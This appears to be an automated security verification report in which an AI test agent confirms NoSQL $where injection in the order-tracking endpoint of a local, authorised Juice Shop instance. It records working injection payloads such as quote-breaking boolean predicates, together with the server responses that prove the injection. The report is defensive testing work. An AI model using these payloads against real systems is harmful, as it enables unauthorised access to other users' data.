# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-22 19:11 UTC · AppSec Verifier 0.1.0a1 (5bd64373, 2026-12-22) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-22 19:11 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 3/3 scheduled findings started (100%) · 3/5 runs including variants
- **Undecided** 1 insufficient evidence (by attempt)
- **Test agent** 27 model calls · 283.47s · $0.8949 at API prices
- **Technical QA** 2 model calls · 17.85s · $0.1326 at API prices
- **Presentation** 4 model calls · 70.22s · $0.3456 at API prices
- **Evidence QA** 2 model calls · 9.96s · $0.1447 at API prices

## Summary

🟥 **2 verified** · 🟨 1 undecided · 3 of 119 findings selected · no rating changed

**Confirmed by assessment severity** 2 high

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| NoSQL injection | 3 | 3 | 2 | 0 | 1 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### NoSQL injection · 2 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (3 variants)** | [T-043](#t-043) · NoSQL $where injection in order tracking | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-042](#t-042) · Input in executable NoSQL predicate — routes/trackOrder.ts:18 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟨 Undecided | [T-097](#t-097) · NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 15, where control 'true #1' was refused (HTTP 403). |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

## Tested findings

### NoSQL injection

<a id="t-043"></a>
#### 🟥 T-043 · NoSQL $where injection in order tracking

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 3 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-043)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 19:14 UTC | [F-043](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-043) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 23, 28: 8.96; true condition, steps 24, 26, 29, 31: 8.96; false condition, steps 25, 27, 30, 32: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/track-order/vrf78524646%27` | anonymous | 500, 2564 bytes |
| 7 | `GET /rest/track-order/vrf78524646` | anonymous | 200, 55 bytes |
| 8 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28459899%3D%3D%3D459899%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 9 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28459899%3D%3D%3D461312%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 10 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28461312%21%3D%3D459899%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 11 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28461312%21%3D%3D461312%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 12 | `GET /rest/track-order/vrf78524646` | anonymous | 200, 55 bytes |
| 13 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28459899%3D%3D%3D459899%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 14 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28459899%3D%3D%3D461312%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 15 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28461312%21%3D%3D459899%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 16 | `GET /rest/track-order/vrf78524646%27%20%26%26%20%28461312%21%3D%3D461312%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 18 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 21 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **23** | `GET /rest/track-order/5267-4c7a8049f7032a81` | anonymous | 200, 351 bytes |
| **24** | `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28197760%3D%3D%3D197760%29%20%…` | anonymous | 200, 351 bytes |
| … | 8 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png](evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png)

![Evidence image evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png](evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-bbfcbf5c0cd37dac-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker appends a boolean JavaScript predicate to a real order id in the track-order path. When the predicate evaluates true, the server still returns the real order's full record (totalPrice 8.96); when false, it returns only the attacker's injected string as a fake orderId with no totalPrice, proving the id is spliced unsanitized into the server-side $where JS expression and the predicate c…
```

**Normal request · step 23** · `GET /rest/track-order/5267-4c7a8049f7032a81` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with real order id
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 24** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28197760%3D%3D%3D197760%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Injected true predicate keeps the real order matched
⟦5267-4c7a8049f7032a81' && (197760===197760) && 'x'=='x⟧: injected JS predicate breaking out of the quoted literal
⟦"totalPrice":8.96⟧: true predicate preserves the real order match
```

```http
GET /rest/track-order/⟦5267-4c7a8049f7032a81' && (197760===197760) && 'x'=='x⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p",⟦"totalPrice":8.96⟧,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 25** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28197760%3D%3D%3D199617%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Injected false predicate suppresses the match
⟦"orderId":"5267-4c7a8049f7032a81' && (197760===199617) && 'x'=='x"⟧: false predicate suppresses the match, only echoing the raw injected id
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (197760===199617) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{⟦"orderId":"5267-4c7a8049f7032a81' && (197760===199617) && 'x'=='x"⟧}]}
```

**Control · step 26** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28199617%21%3D%3D197760%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true-predicate variant also keeps order matched
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (199617!==197760) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Control · step 27** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28199617%21%3D%3D199617%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false-predicate variant also suppresses match
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (199617!==199617) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (199617!==199617) && 'x'=='x"}]}
```

**Normal request · step 28** · `GET /rest/track-order/5267-4c7a8049f7032a81` as anonymous → 200, 351 bytes

```text
Test agent: Repeat baseline (run 2)
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 29** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28197760%3D%3D%3D197760%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat true predicate (run 2)
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (197760===197760) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 30** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28197760%3D%3D%3D199617%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat false predicate (run 2)
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (197760===199617) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (197760===199617) && 'x'=='x"}]}
```

**Outcome · step 31** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28199617%21%3D%3D197760%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true-predicate repeat confirms stable class
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (199617!==197760) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Outcome · step 32** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28199617%21%3D%3D199617%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false-predicate repeat confirms stable class
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (199617!==199617) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (199617!==199617) && 'x'=='x"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 23 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-4c7a8049f7032a81' && {{predicate}} && 'x'=='x
Responses  baseline 200, 55 B · 200, 351 B; crafted 500 · 200, 88 B · 200, 351 B · 200, 98 B

the agent said: "Using a real order id as baseline, an injected && predicate in the quoted $where expression should preserve the match on true and suppress it on false, proving unsanitized interpolation."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-043-bbfcbf5c0cd37dac-exchanges.json`, `evidence/T-043-bbfcbf5c0cd37dac-poc.har`, `evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png`, `evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-943 · injection | [F-043](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-043) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/trackorder.ts|CWE-943`

##### ▫ Variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-943 · injection | [F-043](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-043) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/trackorder.ts|CWE-943`

<a id="t-042"></a>
#### 🟥 T-042 · Input in executable NoSQL predicate — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 19:16 UTC | [F-042](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-042) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 23, 28: "JfgjAX856goMmvuan"; true condition, steps 24, 26, 29, 31: "JfgjAX856goMmvuan"; false condition, steps 25, 27, 30, 32: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/track-order/vrf30cbb0e8'\|\|'1'=='1` | anonymous | 200, 920 bytes |
| 4 | `GET /rest/track-order/vrf30cbb0e8%27` | anonymous | 500, 2564 bytes |
| 9 | `GET /rest/track-order/vrf30cbb0e8` | anonymous | 200, 55 bytes |
| 10 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28719630%3D%3D%3D719630%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 11 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28719630%3D%3D%3D722554%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 12 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28722554%21%3D%3D719630%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 13 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28722554%21%3D%3D722554%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 14 | `GET /rest/track-order/vrf30cbb0e8` | anonymous | 200, 55 bytes |
| 15 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28719630%3D%3D%3D719630%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 16 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28719630%3D%3D%3D722554%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 17 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28722554%21%3D%3D719630%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 18 | `GET /rest/track-order/vrf30cbb0e8%27%20%26%26%20%28722554%21%3D%3D722554%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **23** | `GET /rest/track-order/5267-4c7a8049f7032a81` | anonymous | 200, 351 bytes |
| **24** | `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D241629%29%20%…` | anonymous | 200, 351 bytes |
| **25** | `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D242358%29%20%…` | anonymous | 200, 98 bytes |
| … | 7 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-042-input-in-executable-nosql-predicate-http-1.png](evidence/T-042-input-in-executable-nosql-predicate-http-1.png)

![Evidence image evidence/T-042-input-in-executable-nosql-predicate-http-2.png](evidence/T-042-input-in-executable-nosql-predicate-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-042-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 28, which is not an exact quote from its recorded answer; the excerpt of step 29, which is not an exact quote from its recorded answer. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 31, 32.

```text
Test agent's account: An attacker-controlled orderId path value is concatenated directly into a MongoDB $where JavaScript expression. By appending a boolean sub-expression with && the attacker can force the server to evaluate arbitrary JS: a true sub-expression lets the original matching order be returned in full, a false one suppresses it, proving injected code is executed server-side inside the query engine.
```

**Normal request · step 23** · `GET /rest/track-order/5267-4c7a8049f7032a81` as anonymous → 200, 351 bytes

```text
Test agent: Baseline lookup of a real order by id returns the full order record
⟦GET /rest/track-order/5267-4c7a8049f7032a81⟧: unmodified baseline request
```

```http
⟦GET /rest/track-order/5267-4c7a8049f7032a81⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 24** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D241629%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Injected true predicate appended with && still returns the same full order record
⟦&& (241629===241629) && '1'=='1⟧: injected always-true JS predicate joined with &&
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' ⟦&& (241629===241629) && '1'=='1⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Control · step 25** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D242358%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Injected false predicate suppresses the real record, only a synthetic placeholder is returned
⟦"orderId":"5267-4c7a8049f7032a81' && (241629===242358) && '1'=='1"⟧: false predicate suppresses real record, only echoes the injected string
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (241629===242358) && '1'=='1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{⟦"orderId":"5267-4c7a8049f7032a81' && (241629===242358) && '1'=='1"⟧}]}
```

**Attack · step 26** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D241629%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second independent true predicate pair again returns the full real order record
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (242358!==241629) && '1'=='1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Control · step 27** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D242358%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false predicate pair again suppresses the record
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (242358!==242358) && '1'=='1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (242358!==242358) && '1'=='1"}]}
```

**Normal request · step 28** · `GET /rest/track-order/5267-4c7a8049f7032a81` as anonymous → 200, 351 bytes

```text
Test agent: Repeat baseline lookup, same full record
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 29** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D241629%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat true predicate, record returned again
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (241629===241629) && '1'=='1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Outcome · step 30** · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28241629%3D%3D%3D242358%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat false predicate, record suppressed, confirming attacker controls query logic via injected JS
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81' && (241629===242358) && '1'=='1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (241629===242358) && '1'=='1"}]}
```

**Attack · step 31** (true condition, second form) · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D241629%29%20%…` as anonymous → 200, 351 bytes

```text
Compared with the false condition, second form in step 32: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-4c7a8049f7032a81' && (242358!==242358) && '1'=='1" → "5267-4c7a8049f7032a81"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D241629%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"JfgjAX856goMmvuan"}]}
```

**Attack · step 32** (false condition, second form) · `GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D242358%29%20%…` as anonymous → 200, 98 bytes

```text
Compared with the normal request in step 23: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-4c7a8049f7032a81" → "5267-4c7a8049f7032a81' && (242358!==242358) && '1'=='1"; /data/0/email: "*dm*n@j**c*-sh.*p" → absent.
```

```http
GET /rest/track-order/5267-4c7a8049f7032a81%27%20%26%26%20%28242358%21%3D%3D242358%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-4c7a8049f7032a81' && (242358!==242358) && '1'=='1"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 22 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-4c7a8049f7032a81' && {{predicate}} && '1'=='1
Responses  baseline 200, 55 B · 200, 351 B; crafted 500 · 200, 88 B · 200, 351 B · 200, 98 B

the agent said: "Using a real orderId as baseline, the $where predicate 'this.orderId === "<id>"' matches that record; an AND-joined injected predicate then determines whether that single record is still returned (true) or suppressed (false), proving unsanitized interpolation into the $where JS predicate."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-042-exchanges.json`, `evidence/T-042-poc.har`, `evidence/T-042-input-in-executable-nosql-predicate-http-1.png`, `evidence/T-042-input-in-executable-nosql-predicate-http-2.png` · [test details](#details-t-042)

<a id="t-097"></a>
#### 🟨 T-097 · NoSQL operator injection in review like — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-22 19:18 UTC | [F-097](../../../../../../results/juice-shop/standard/20261222-155709_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-097) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 15, where control 'true #1' was refused (HTTP 403).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 8 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 14 | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| 15 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 7 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 15, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 15, where control 'true #1' was refused (HTTP 403).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 316 B; crafted 400 · 404 · 403, 23 B

the agent said: "The id field in POST /rest/products/reviews is used unvalidated as the _id MongoDB predicate; a NoSQL operator object injected via bracket-style challenge (q[$in] style membership controls) changes which review matches, proving operator injection via behavioral difference (status/404 vs match)."

experiment check: the controls stopped at step 15, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-097-poc.har`, `evidence/T-097-nosql-operator-injection-in-review-like-http-1.png` · [test details](#details-t-097)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-043"></a>
<details>
<summary>T-043 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/:id
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/track-order/:id
